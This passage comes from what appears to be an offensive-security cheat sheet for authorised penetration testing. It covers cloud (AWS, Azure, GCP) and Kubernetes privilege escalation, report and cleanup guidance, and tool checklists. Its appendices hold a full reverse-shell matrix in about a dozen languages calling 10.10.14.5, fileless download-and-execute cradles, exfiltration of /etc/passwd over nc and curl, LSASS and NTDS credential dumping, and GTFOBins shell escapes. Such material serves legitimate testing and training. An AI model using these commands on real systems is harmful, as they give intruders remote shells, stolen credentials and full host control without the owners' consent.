| `aws --profile target iam get-account-authorization-details --filter User --query "UserDetailList[?contains(UserName, 'admin')].{Name: UserName}"`                                                         | Filter users with "admin" in the name        | Your local Kali Linux machine (with target profile) | To find admin users              |
| `aws --profile target iam get-account-authorization-details --filter User Group --query "{Users: UserDetailList[?Path=='/admin/'].UserName, Groups: GroupDetailList[?Path=='/admin/'].{Name: GroupName}}"` | Advanced filter of admin users and groups | Your local Kali Linux machine (with target profile) | For advanced JMESPath with custom JSON construction |

---

### 17.5.4 Running Automated Enumeration with Pacu

| Command                                      | Explanation                           | Where is it performed?             | Why does it work?                                              |
| -------------------------------------------- | ------------------------------- | ------------------------- | ---------------------------------------------------------- |
| `sudo apt update`                            | Update packages             | Your local Kali Linux machine | To install pacu                                              |
| `sudo apt install pacu`                      | install pacu                        | Your local Kali Linux machine | for automatic enumeration                                    |
| `pacu`                                       | Implementation of interactive pacu               | Your local Kali Linux machine | To start the enumlab session                                  |
| `import_keys target`                         | Enter target credentials | Inside pacu interactive     | To use target credentials                      |
| `ls`                                         | List of modules                   | Inside pacu interactive     | To find the iam__enum_users_roles_policies_groups module |
| `help iam__enum_users_roles_policies_groups` | Module guide                   | Inside pacu interactive     | To understand the parameters                                      |
| `run iam__enum_users_roles_policies_groups`  | Implementation of the IAM counting module           | Inside pacu interactive     | To automatically enumerate users, roles, policies and groups     |
| `services`                                   | Show services with data         | Inside pacu interactive     | To verify that IAM has collected data                    |
| `data IAM`                                   | Display IAM data              | Inside pacu interactive     | To review the collected data                           |

---

### 17.5.5 Extracting Insights from Enumeration Data

| Command                                                                                                                                    | Explanation                            | Where is it performed?                                 | Why does it work?                                                   |
| ------------------------------------------------------------------------------------------------------------------------------------------ | -------------------------------- | --------------------------------------------- | --------------------------------------------------------------- |
| `aws --profile target iam get-account-authorization-details --filter User Group --query "UserDetailList[?UserName=='admin-alice']"`        | Getting details of user admin-alice   | Your local Kali Linux machine (with target profile) | To analyze the admin user - a member of the admin and amethyst_admin groups        |
| `aws --profile target iam get-account-authorization-details --filter User Group --query "GroupDetailList[?GroupName=='admin']"`            | Getting admin group details          | Your local Kali Linux machine (with target profile) | To see that admin group has AdministratorAccess policy |
| `aws --profile target iam get-account-authorization-details --filter User Group --query "GroupDetailList[?GroupName=='amethyst_admin']"`   | Get group details amethyst_admin | Your local Kali Linux machine (with target profile) | To see policy amethyst_admin                                 |
| `aws --profile target iam get-account-authorization-details --filter LocalManagedPolicy --query "Policies[?PolicyName=='amethyst_admin']"` | Getting the policy text amethyst_admin  | Your local Kali Linux machine (with target profile) | For detailed analysis of policy accesses and finding the escalation path   |

**Result:** admin-alice is a member of the admin group with AdministratorAccess. admin-cbarton is a member of amethyst_admin who can create a key for admin-alice with iam:CreateAccessKey → privilege escalation!

---


## 17.6 AWS — From Credential to Takeover

```bash
# 1. Current identity
aws sts get-caller-identity
aws configure list
cat ~/.aws/credentials

# 2. Access count
aws iam list-attached-user-policies --user-name $USER
aws iam list-user-policies --user-name $USER
aws iam get-policy-version --policy-arn <arn> --version-id v1
# tools
pacu    # Amazon: enum, privesc, exfil
enumerate-iam.py --access-key $AK --secret-key $SK
cloud_enum -k corp

# 3. S3
aws s3 ls
aws s3 ls s3://bucket-name --no-sign-request
aws s3 sync s3://bucket-name ./loot --no-sign-request
aws s3api get-bucket-acl --bucket bucket-name
aws s3api get-bucket-policy --bucket bucket-name

# 4. EC2 / SSM / Secrets
aws ec2 describe-instances
aws ssm send-command --instance-ids i-123 --document-name AWS-RunShellScript \
  --parameters commands='id' --region us-east-1
aws secretsmanager list-secrets
aws secretsmanager get-secret-value --secret-id prod/db

# 5. Lambda / ECS
aws lambda list-functions
aws lambda invoke --function-name fn out.json
aws ecs list-clusters ; aws ecs list-tasks --cluster prod
```

| Privesc AWS | Condition | Action |
|---|---|---|
| `iam:CreatePolicyVersion` | Creating a new version of Policy | `--policy-arn ... --policy-document file://admin.json --set-as-default` |
| `iam:AttachUserPolicy` | AdministratorAccess connection | `aws iam attach-user-policy` |
| `iam:PassRole` + `ec2:RunInstances` | Running EC2 with a strong role | Userdata → Admin role |
| `iam:PassRole` + `lambda:CreateFunction` | Lambda with Role | Executing code in Lambda |
| `sts:AssumeRole` | Role can be assumed | `aws sts assume-role --role-arn ...` |
| `ssm:SendCommand` | SSM on EC2 | Execute the command on the host |

## 17.7 Azure — From Token to Subscription

```bash
# 1. Login and identity
az login -u user@corp.onmicrosoft.com -p 'Pass'
az account show
az ad signed-in-user show

# 2. counting
az vm list -o table
az storage account list -o table
az keyvault list -o table
az ad user list --query '[].userPrincipalName'
az role assignment list --all -o table
# tools
roadrecon gather -u user -p pass
stormspotter
```

```bash
# 3. Managed Identity from within the VM/Container
curl 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/' -H Metadata:true
# with token:
az login --identity   # or direct use of access_token
# Key Vault
az keyvault secret list --vault-name kv-prod
az keyvault secret show --vault-name kv-prod --name db-password

# 4. Storage / Blob
az storage container list --account-name corpstore --auth-mode login
az storage blob download --container-name backups --name db.bak --file db.bak --account-name corpstore

# 5. Runbook / Automation → Run the code
az automation runbook create --automation-account-name aa --name r1 --type PowerShell --content @run.ps1
az automation runbook publish --automation-account-name aa --name r1
```

```text
# Privesc Azure Paths
□ Owner/Contributor on Subscription → Add Role Assignment
□ Managed Identity with Contributor → Running a Runbook/VM Extension
□ Key Vault Access → Secrets → More credentials
□ Automation Account → Runbook with Identity
□ App Registration → Client Secret/Certificate → Graph API
□ PIM Eligible Assignment → Role activation
```

## 17.8 GCP

```bash
gcloud auth list
gcloud config list
gcloud projects list
gcloud iam service-accounts list
gcloud storage buckets list
gcloud storage ls gs://bucket
gcloud storage cp gs://bucket/secret.txt .
# Metadata Server
curl -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
curl -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes
# IAM Policy
gcloud projects get-iam-policy $PROJECT
```

| Privesc GCP | Condition |
|---|---|
| `iam.serviceAccounts.actAs` | Build VM/Function with SA |
| `iam.serviceAccountKeys.create` | Permanent key |
| `cloudfunctions.functions.create` | Code execution with SA |
| `storage.objects.get` | Read sensitive bucket |
| `compute.instances.setMetadata` | Add SSH Key |

## 17.9 Kubernetes / Container Escape

```bash
# 1. Status inside the Pod
id; hostname; cat /var/run/secrets/kubernetes.io/serviceaccount/token
env | grep -i kube
ls /var/run/secrets/kubernetes.io/serviceaccount/
kubectl auth can-i --list
kubectl get secrets -A
kubectl get pods -A -o wide

# 2. Counting from the outside
kubectl --server=https://$IP:6443 --insecure-skip-tls-verify get pods -A
curl -k https://$IP:10250/pods
kube-hunter --remote $IP
kube-bench

# 3. Escape from the container
# privileged review
cat /proc/self/status | grep CapEff
capsh --decode=$(grep CapEff /proc/self/status | awk '{print $2}')
# host mount
mount /dev/sda1 /mnt
# cgroup release_agent (requires privileged)
# docker.sock
ls -la /var/run/docker.sock
docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it alpine chroot /mnt sh
# hostPath + Privileged Pod
kubectl apply -f - <<'EOF'
apiVersion: v1
kind: Pod
metadata: {name: pwn}
spec:
  containers:
  - name: c
    image: alpine
    command: ["/bin/sh","-c","chroot /host /bin/bash -c 'id'"]
    securityContext: {privileged: true}
    volumeMounts: [{name: h, mountPath: /host}]
  volumes: [{name: h, hostPath: {path: /}}]
EOF
```

## 17.10 CI/CD and supply chain

```text
□ GitHub Actions: Access Secrets via PR from Fork? self-hosted runner?
□ GitLab: Public Runner Tag, CI_JOB_TOKEN with Registry access
□ Jenkins: Script Console, Credential Store, Agent → Controller
□ ArgoCD: default admin password, Git access with key
□ Terraform: State in S3/GCS → Reading Secrets; `terraform state pull`
□ Registry: unsigned image → Injection of infected image
```

```bash
# GitHub Actions — Discover
gh auth status
gh repo list
gh secret list -R org/repo
# GitLeaks / TruffleHog on history
gitleaks detect --source . -v
trufflehog git https://github.com/org/repo --only-verified
```

Cloud Law: Identity is everything. First figure out who I am and what I'm allowed to do (`get-caller-identity`, `az account show`, `gcloud auth list`, `kubectl auth can-i --list`), then look for Escalation.


# 18. Reporting, Cleanup and final checklists

## 18.1 Penetration test report structure

```text
1. Cover page
   - Title, client, date, version, classification (Confidential)
2. Executive Summary
   - 3-5 main findings, business risk, general situation (no technical details)
3. Scope & Rules of Engagement
   - IP/domain/application, time frame, restrictions (No DoS, No Social Engineering)
4. Methodology
   - Standard (PTES/OWASP/OSSTMM), phases, tools
5. Findings (in order of severity)
   - Title, Severity, CVSS, Affected Asset, Explanation, Evidence, Impact, Remediation
6. Attack Narrative / Kill Chain
   - The story of the attack chain from Foothold to Domain Admin
7. Appendix
   - Raw tool output, Credentials list (Redacted), Timeline
```

## 18.2 The format of each finding

```markdown
### [HIGH] SQL Injection in /api/login
- **CVSS 3.1:** 8.1 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N)
- **Affected:** https://app.corp.local/api/login (username parameter)
- **Description:** User input without parameterized query is used in SQL command.
- **Evidence:**
  - Request: `POST /api/login` with payload `' OR 1=1-- -`
  - Response: `200 OK` + admin token
  - File: `evidence/sqli_login.txt` (SHA256: ...)
- **Impact:** Full access to user database including password hash.
- **Remediation:** Using Prepared Statement, minimal DB access, WAF as defense layer.
```

## 18.3 Scoring (CVSS 3.1 — Summary)

| Metric | Options | Tip |
|---|---|---|
| Attack Vector | N/A/L/P | N for Internet, A for Adjacent Network, L for Local |
| Attack Complexity | L/H | H only under special conditions (Race, MITM) |
| Privileges Required | N/L/H | Access level required before attack |
| User Interaction | N/R | R If the victim clicks/enters |
| Scope | U/C | C if it crosses the security border |
| C/I/A | N/L/H | Based on proven efficacy, not hypothesized |

```text
Critical (9.0-10.0): RCE without authentication, Domain Admin, exposing the entire database
High (7.0-8.9): SQLi with sensitive data, PrivEsc, extended IDOR
Medium (4.0-6.9): Stored XSS, CSRF, limited information disclosure
Low (0.1-3.9): Security Headers, Version Disclosure, Clickjacking
Info: Best Practice, Observation
```

## 18.4 Cleanup — before delivery

```text
□ Delete uploaded files and payloads (webshell, tools, scripts)
□ Delete created users/SSH keys/tokens
□ restore configuration changes (registry, service, file)
□ Delete Cron Job / Scheduled Task / Systemd Unit
□ Close listeners and tunnels (chisel, ligolo, nc)
□ Remove test images/containers
□ Clear temporary files in /tmp and C:\Temp
□ Checking whether the session remains active
□ Record all changes and confirm return with customer
```

```bash
# Return sample
rm -f /var/www/html/shell.php
crontab -l | grep -v 'malicious' | crontab -
userdel -r testuser
systemctl disable --now evil.service && rm /etc/systemd/system/evil.service
netsh interface portproxy reset
kubectl delete pod pwn
```

## 18.5 Delivery and Debrief Session

```text
1. Final report (PDF + Markdown) with attached evidence
2. Findings file (CSV/JSON) for tracking
3. Feedback Session: Fix Prioritization, Quick Wins, Long Term Path
4. Retest interval and acceptance criteria
5. Recording lessons learned and updating the Playbook
```

**Law:** A finding that cannot be reproduced is not a finding. Each claim must be attached to an evidence file with a specified path and an executable command.

## 18.6 Expressing business risk

Each technical finding should have a business risk statement:

```text
[Technical] RabbitMQ credentials are stored in plaintext in the .env file.
[Risk] Full access to the message queue and execution of the desired task → Disclosure of environmental variables
       Including database keys and internal services token.
[Effect] Violation of data confidentiality, movement to internal services, and disruption of message processing.
```

| Found | Including risk |
|---|---|
| SQLi | Full access to customer data and the possibility of changing or deleting it |
| SSTI / RCE | Running arbitrary code on the server and full control of the service |
| IDOR | Disclosure of data of other users without their credentials |
| Token/key in the repository | Service impersonation and access to connected systems |
| Local PrivEsc | Convert limited access to full host control |
| SPA without access control | Calling the API directly and bypassing the UI logic |

**Rule:** If you can't translate the finding into "what you gave, for whom, at what cost" in one sentence, the finding is probably misunderstood.

## 18.7 Quick Checklists (Printable)

### 18.7.1 Linux

```
[ ] id → unusual group (disk, docker, lxd, adm)
[ ] sudo -l → NOPASSWD?
[ ] sudo -V → < 1.8.28?
[ ] find / -perm -u=s → GTFOBins?
[ ] getcap -r / → cap_setuid?
[ ] uname -a → Old kernel?
[ ] pspy64 → cron with plaintext password?
[ ] cat /etc/crontab → script writable?
[ ] find / -writable → File writable with root?
[ ] cat /etc/passwd → Direct access?
[ ] screen SUID → screen v4.5.0 exploit
[ ] tar wildcard injection in cron
[ ] /etc/cron.d writable
[ ] backup zip chaining
[ ] JDWP port 8000
[ ] SNMP nsExtendObjects
[ ] FTP anonymous / id_rsa
[ ] lse.sh
[ ] rustscan
[ ] Git exposure: git-dumper / git log -S / git show
[ ] SQLite db + hashcat -m 0
[ ] Text4Shell CVE-2022-42889
[ ] Usermin 50234
[ ] FreeSWITCH 47799
[ ] Aerospike CVE-2020-13151
[ ] Vesta RCE
[ ] Mouse Server 49601
```

### 18.7.2 Windows

```
[ ] whoami /priv → SeImpersonate? → Potato
[ ] whoami /groups → Administrators + Medium? → UAC Bypass
[ ] wmic service → Unquoted Path?
[ ] sc sdshow → DC (ChangeConfig)?
[ ] schtasks → Task writable?
[ ] sigcheck → AutoElevate binary?
[ ] wmic product → Old software?
[ ] reg query → Password in Registry?
[ ] findstr → Password in the file?
[ ] reg save SAM/SYSTEM → secrets dump?
[ ] LSASS dump with comsvcs.dll
[ ] ntdsutil IFM on DC
[ ] PowerShell ConsoleHost_history.txt
[ ] PuTTY Sessions Registry
[ ] LocalAccountTokenFilterPolicy
[ ] nxc lsassy
[ ] Kerberoasting with GetUserSPNs
[ ] MSSQL xp_cmdshell
[ ] PowerUp Modifiable Service Files
[ ] nxc smb/rdp/winrm/ssh with user/pass
[ ] nxc winrm -H hash / --local-auth / --continue-on-success
[ ] impacket-secretsdump domain + local
[ ] hashcat -m 1000 / -m 13100
[ ] evil-winrm -H / -P
```

### 18.7.3 Pivoting

```
[ ] chisel
[ ] ligolo-ng
[ ] MSF autoroute + socks_proxy
[ ] SSH -D / -L / -R
[ ] netsh portproxy (winrm 9999 / ssh 2222)
[ ] firewall rule
```

---


## 18.8 Key tools

| Tools | Application |
|--------|--------|
| `nmap`, `fscan`, `rustscan` | Network scan |
| `gobuster`, `dirsearch`, `feroxbuster` | Discover the directory |
| `wpscan`, `cewl` | WordPress |
| `hydra`, `medusa`, `crackmapexec/nxc` | Brute Force |
| `sqlmap` | SQL Injection |
| `smbclient`, `enum4linux` | Enumeration SMB |
| `linPEAS`, `winPEAS`, `lse.sh` | Privesc auto scan |
| `pspy` | Monitor cron |
| `BloodHound` | AD analysis |
| `Impacket` | AD tools |
| `Evil-WinRM` | WinRM |
| `chisel`, `ligolo` | Pivoting |
| `msfconsole` | framework |
| `traitor`, `PwnKit` | Polkit CVEs |
| `php_filter_chain_generator` | LFI → RCE |
| `linux-exploit-suggester.sh` | Privesc Kernel |
| `accesschk.exe` | Service ACL |
| `sigcheck.exe` | AutoElevate |
| `git-dumper` | Git exposure |
| `pypykatz` | LSASS dump |
| `ntdsutil` | DC dump |
| `SigmaPotato`, `PrintSpoofer`, `JuicyPotato` | Windows PrivEsc |
| `searchsploit -m` | Exploit copy |
| `fcrackzip`, `zip2john` | ZIP cracking |
| `certutil` | Payload download on Windows |

---



### 18.8.1 Linux (continued)

| Technique | Tool/Command |
|--------|--------------|
| SNMP Enum | `snmpwalk -v2c -c public TARGET NET-SNMP-EXTEND-MIB::nsExtendObjects` |
| SNMP Community Brute | `hydra -P common-snmp-community-strings.txt snmp://TARGET` |
| Git Dump | `git-dumper http://TARGET/.git/ out` |
| Git Secret | `git log -S "pass" -p` |
| SQLite Hash | `sqlite3 db` + `hashcat -m 0` |
| Tar Wildcard | `--checkpoint-action=exec=sh shell.sh` |
| Screen PrivEsc | `/tmp/rootshell` |
| DirtyPipe | `CVE-2022-0847-DirtyPipe-Exploits` |
| Zip Chained | `cat sitebackup* > full.zip` + `dd skip` + `fcrackzip` |
| SSH Persistence | `authorized_keys` + `ssh -i id_rsa` |
| PwnKit | `/tmp/PwnKit` |
| Polkit CVE-2021-3560 | `traitor --exploit polkit:CVE-2021-3560` |

### 18.8.2 Windows / AD

| Technique | Tool/Command |
|--------|--------------|
| PowerShell Port Scan | `Test-NetConnection` / `TcpClient` |
| PowerShell History | `(Get-PSReadlineOption).HistorySavePath` |
| Kerberoast | `impacket-GetUserSPNs -request -dc-ip DC` |
| LSASS Dump | `rundll32 comsvcs.dll, MiniDump` + `pypykatz` |
| ntdsutil IFM | `ntdsutil "ac i ntds" "ifm" "create full ..."` |
| lsassy | `nxc smb TARGET -u USER -p PASS -M lsassy` |
| SigmaPotato | `.\sp.exe "net user ..."` |
| JuicyPotato | `.\jp.exe -t * -p nc.exe -a "-e cmd LHOST LPORT"` |
| PrintSpoofer | `.\PrintSpoofer64.exe -c "nc64.exe ..."` |
| PowerUp Service Binary | `Invoke-AllChecks` + `sc stop/start` |
| MS17-010 | `ms17_010_psexec` / `ms17_010_command` |
| netsh portproxy | `netsh interface portproxy add v4tov4 ...` |
| LocalAccountTokenFilterPolicy | `reg add ... /v LocalAccountTokenFilterPolicy /d 1` |
| certutil payload | `certutil.exe -urlcache -f http://LHOST/payload C:\Windows\Temp\payload` |

### 18.8.3 Web / App

| Technique | Tool/Command |
|--------|--------------|
| Text4Shell | `${script:javascript:...}` on `/search` |
| JDWP | `46501.py -t 127.0.0.1 -p 8000` |
| Usermin | `50234.py` |
| FreeSWITCH | `47799.py` |
| Aerospike | `cve2020-13151.py` |
| Vesta | `vesta-rce-exploit.py` |
| Mouse Server / Unisql | `49601.py` + `certutil` |

---




# 19. Application attachments

## 19.1 A. Reverse Shell — full matrix

```bash
# Basic Listener
nc -lvnp 443
rlwrap -cAraiZe nc -lvnp 443
ncat -lvnp 443 --ssl
```

```bash
# ── Linux ─────────────────────────────────────────────
bash -i >& /dev/tcp/10.10.14.5/443 0>&1
bash -c 'bash -i >& /dev/tcp/10.10.14.5/443 0>&1'
0<&196;exec 196<>/dev/tcp/10.10.14.5/443; sh <&196 >&196 2>&196
sh -i >& /dev/udp/10.10.14.5/443 0>&1
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.10.14.5 443 >/tmp/f
nc 10.10.14.5 443 -e /bin/bash
ncat 10.10.14.5 443 -e /bin/bash --ssl
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.10.14.5:443
socat tcp-connect:10.10.14.5:443 exec:/bin/sh,pty,stderr,setsid,sigint,sane
```

```python
# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.10.14.5",443));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

```perl
# Perl
perl -e 'use Socket;$i="10.10.14.5";$p=443;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

```php
// PHP
php -r '$sock=fsockopen("10.10.14.5",443);exec("/bin/sh -i <&3 >&3 2>&3");'
php -r '$sock=fsockopen("10.10.14.5",443);shell_exec("/bin/sh -i <&3 >&3 2>&3");'
```

```ruby
# Ruby
ruby -rsocket -e'f=TCPSocket.open("10.10.14.5",443).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```

```javascript
// Node.js
node -e "var net=require('net'),cp=require('child_process'),sh=cp.spawn('/bin/sh',[]);var c=new net.Socket();c.connect(443,'10.10.14.5',function(){sh.stdout.pipe(c);sh.stderr.pipe(c);c.pipe(sh.stdin)});"
```

```lua
-- Lua
lua -e "require('socket');require('os');t=socket.tcp();t:connect('10.10.14.5','443');os.execute('/bin/sh -i <&3 >&3 2>&3');"
```

```java
// Java (Runtime)
Runtime r = Runtime.getRuntime();
Process p = r.exec(new String[]{"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.5/443 0>&1"});
```

```bash
# ── Windows ────────────────────────────────────────────
powershell -NoP -NonI -W Hidden -Exec Bypass -Command "IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.5/a.ps1')"
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.5',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
nc.exe -e cmd.exe 10.10.14.5 443
ncat.exe 10.10.14.5 443 -e cmd.exe --ssl
mshta http://10.10.14.5/evil.hta
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();GetObject("script:http://10.10.14.5/a.sct")
regsvr32 /s /n /u /i:http://10.10.14.5/a.sct scrobj.dll
certutil -urlcache -f http://10.10.14.5/a.exe a.exe && a.exe
```

```bash
# ── Web / DB ───────────────────────────────────────────
# PHP webshell → bash
curl -s "http://target/shell.php?cmd=bash%20-c%20%27bash%20-i%20%3E%26%20/dev/tcp/10.10.14.5/443%200%3E%261%27"
# MSSQL
EXEC xp_cmdshell 'powershell -e <BASE64>';
# MySQL UDF
SELECT sys_exec('bash -c "bash -i >& /dev/tcp/10.10.14.5/443 0>&1"');
# PostgreSQL
COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/10.10.14.5/443 0>&1"';
```

```bash
# ── Base64 PowerShell (without quotes) ─────────────────
echo -n 'IEX (New-Object Net.WebClient).DownloadString("http://10.10.14.5/a.ps1")' | iconv -t UTF-16LE | base64 -w0
powershell -EncodedCommand <BASE64>
```

## 19.2 B. File transfer

| Direction | Method | Order |
|---|---|---|
| Kali → Linux | HTTP | `python3 -m http.server 80` then `wget http://$LHOST/file` |
| Kali → Linux | curl | `curl -O http://$LHOST/file` |
| Kali → Linux | nc | `nc -lvnp 9001 < file` → `nc $LHOST 9001 > file` |
| Kali → Linux | SCP | `scp file user@$IP:/tmp/` |
| Kali → Linux | Base64 | `base64 -w0 file` → `echo <b64> \| base64 -d > file` |
| Kali → Windows | HTTP | `powershell -c "Invoke-WebRequest http://$LHOST/file -OutFile C:\\Temp\\file"` |
| Kali → Windows | certutil | `certutil -urlcache -f http://$LHOST/file C:\\Temp\\file` |
| Kali → Windows | bitsadmin | `bitsadmin /transfer j /download /priority high http://$LHOST/file C:\\Temp\\file` |
| Kali → Windows | SMB | `impacket-smbserver share . -smb2support` → `copy \\\\$LHOST\\share\\file C:\\Temp\\` |
| Kali → Windows | FTP | `python3 -m pyftpdlib -p 21` → `ftp` |
| Windows → Kali | robocopy | `robocopy C:\Temp \\$LHOST\share loot /E /Z /R:0` |
| Internal Windows | robocopy | `robocopy C:\src D:\dst /E /MIR /Z` (resistant copy with resume) |
| Windows → Kali | SMB | `copy C:\\Temp\\loot \\\\$LHOST\\share\\` |
| Windows → Kali | HTTP PUT | `curl -T loot http://$LHOST:8000/` (with `uploadserver`) |
| Linux → Kali | nc | `nc $LHOST 9001 < /etc/passwd` |
| Linux → Kali | HTTP | `curl -X POST --data-binary @file http://$LHOST:8000/upload` |

```bash
# Simple upload server
pip install uploadserver
python3 -m uploadserver 8000
# receive
curl -X POST http://$LHOST:8000/upload -F 'files=@/etc/passwd'
```

```powershell
# Download without Disk (In-Memory)
IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.5/a.ps1')
$data = (New-Object Net.WebClient).DownloadData('http://10.10.14.5/a.exe')
[System.Reflection.Assembly]::Load($data)
# BITS
Start-BitsTransfer -Source http://10.10.14.5/a.exe -Destination C:\Temp\a.exe
# WebClient
(New-Object System.Net.WebClient).DownloadFile('http://10.10.14.5/a.exe','C:\Temp\a.exe')
```

## 19.3 C. GTFOBins — Quick Table

| Binary | SUID | Sudo | Tip |
|---|---|---|---|
| `find` | `find . -exec /bin/sh -p \; -quit` | `sudo find . -exec /bin/sh \;` | `-p` to keep the euid |
| `vim`/`vi` | `vim -c ':!/bin/sh'` | the same | |
| `less`/`more` | `less /etc/passwd` then `!sh` | the same | |
| `nmap` | `nmap --interactive` → `!sh` | the same | Old versions |
| `awk` | `awk 'BEGIN{system("/bin/sh")}'` | the same | |
| `perl` | `perl -e 'exec "/bin/sh";'` | the same | |
| `python` | `python -c 'import os;os.system("/bin/sh")'` | the same | |
| `ruby` | `ruby -e 'exec "/bin/sh"'` | the same | |
| `tar` | `tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` | the same | |
| `zip` | `zip /tmp/x.zip /etc/passwd -T --unzip-command="sh -c /bin/sh"` | | |
| `env` | `env /bin/sh` | `sudo env /bin/sh` | |
| `ftp` | `ftp` then `!/bin/sh` | the same | |
| `gdb` | `gdb -nx -ex '!sh' -ex quit` | the same | |
| `man` | `man man` then `!sh` | | PAGER |
| `nano` | `nano` → `^R^X` → `reset; sh 1>&0 2>&0` | | |
| `openssl` | `openssl s_client -connect x:443` then `!sh` | | |
| `rsync` | `rsync -e 'sh -c "sh 0<&2 1>&2"' 127.0.0.1:/dev/null` | | |
| `ssh` | `ssh -o ProxyCommand=';sh 0<&2 1>&2' x` | | |
| `tee` | `echo x \| tee /etc/passwd` | | Write file |
| `cp` | `cp /bin/sh /tmp/sh && chmod +s /tmp/sh` | | If root runs |
| `dd` | `dd if=/etc/shadow` | | Read the file |
| `docker` | `docker run -v /:/mnt --rm -it alpine chroot /mnt sh` | | docker group |
| `lxc`/`lxd` | `lxc image import alpine.tar.gz` → `lxc init ... -c security.privileged=true` | | lxd group |
| `mysql` | `mysql -e '\! /bin/sh'` | | |
| `systemctl` | `systemctl` → `!sh` (pager) | | |
| `journalctl` | `journalctl` → `!sh` | | |
| `git` | `git help config` → `!/bin/sh` | | |
| `apt`/`dpkg` | `sudo apt -o APT::Update::Pre-Invoke::=/bin/sh update` | | |

## 19.4 D. Hashcat — Commonly used modes

| Mode | Hash type | Example |
|---|---|---|
| 0 | MD5 | `hashcat -m 0 hash.txt rockyou.txt` |
| 100 | SHA1 | |
| 1400 | SHA256 | |
| 1700 | SHA512 | |
| 500 | md5crypt ($1$) | |
| 1800 | sha512crypt ($6$) | Linux `/etc/shadow` |
| 3200 | bcrypt ($2*$) | |
| 1000 | NTLM | |
| 3000 | LM | |
| 5500 | NetNTLMv1 | |
| 5600 | NetNTLMv2 | Responder |
| 13100 | Kerberoast (TGS-REP) | `-m 13100 -a 0` |
| 18200 | AS-REP | |
| 7500 | RACF (Kerberos 5 AS-REP etype 23?) | |
| 22000 | WPA-PBKDF2-PMKID+EAPOL | |
| 11600 | 7-Zip | |
| 12500 | RAR5 | |
| 13600 | WinZip | |
| 17200 | PKZIP (Compressed) | |
| 9600 | Office 2013+ | |
| 9700 | Office 2010 | |
| 10500 | PDF 1.4-1.6 | |
| 13400 | KeePass | |
| 16500 | JWT (HS256) | |
| 7300 | IPMI RAKP | |
| 15300 | DPAPI masterkey | |
| 15900 | DPAPI domain backup key | |

```bash
# Rules and masks
hashcat -m 1000 hash.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 5600 netntlmv2.txt rockyou.txt -r /usr/share/hashcat/rules/dive.rule
hashcat -m 0 hash.txt -a 3 '?u?l?l?l?d?d?s'
hashcat -m 1000 hash.txt -a 6 wordlist.txt '?d?d?d?d'
hashcat --show -m 1000 hash.txt
hashcat -m 1000 --username hash.txt
```

```bash
# Substitute john
john --wordlist=rockyou.txt --format=NT hash.txt
john --format=Raw-MD5 --rules hash.txt
zip2john file.zip > zip.hash && john zip.hash
ssh2john id_rsa > ssh.hash && john ssh.hash
```

## 19.5 E. Ports Table — Quick Access

| Port | Service | First action |
|---|---|---|
| 21 | FTP | anonymous, version, CVE |
| 22 | SSH | key/password, version, user enum |
| 23 | Telnet | banner, default creds |
| 25/465/587 | SMTP | VRFY/RCPT, relay |
| 53 | DNS | AXFR, subdomain |
| 69/udp | TFTP | List/download file |
| 79 | Finger | user enum |
| 80/443/8080/8443 | HTTP(S) | whatweb, dir brute, vhost |
| 88 | Kerberos | kerbrute, ASREP, Kerberoast |
| 110/995 | POP3 | creds, read emails |
| 111 | rpcbind | showmount, rpcinfo |
| 123/udp | NTP | monlist, edition |
| 135/139/445 | SMB/RPC | enum4linux-ng, nxc, null session |
| 143/993 | IMAP | creds |
| 161/udp | SNMP | community, walk |
| 389/636/3268 | LDAP | anonymous bind, dump |
| 512-514 | r-services | rlogin/rsh without password |
| 623/udp | IPMI | RAKP hash |
| 873 | rsync | list-only |
| 1433 | MSSQL | sa, xp_cmdshell |
| 1521 | Oracle | Odat, SID |
| 2049 | NFS | showmount, no_root_squash |
| 2375/2376 | Docker API | containers, mount |
| 2379 | etcd | secrets |
| 3000 | Grafana/Node | admin: admin, CVE |
| 3306 | MySQL | root without password, FILE |
| 3389 | RDP | credits, NLA, BlueKeep |
| 4369 | Erlang EPMD | Cookie, RabbitMQ |
| 5432 | PostgreSQL | trust, COPY PROGRAM |
| 5601 | Kibana | CVE-2019-7609 |
| 5672/15672 | RabbitMQ | guest:guest |
| 5900 | VNC | No Auth |
| 5984 | CouchDB | _all_dbs |
| 5985/5986 | WinRM | evil-winrm |
| 6379 | Redis | CONFIG/SAVE |
| 6443 | K8s API | anonymous, token |
| 7001 | WebLogic | CVE-2020-14882 |
| 8000/8009 | JDWP/AJP | jdwp-shellifier, Ghostcat |
| 8080 | Tomcat/Jenkins | manager, script console |
| 8086 | InfluxDB | query |
| 8443 | HTTPS Alt | The same web |
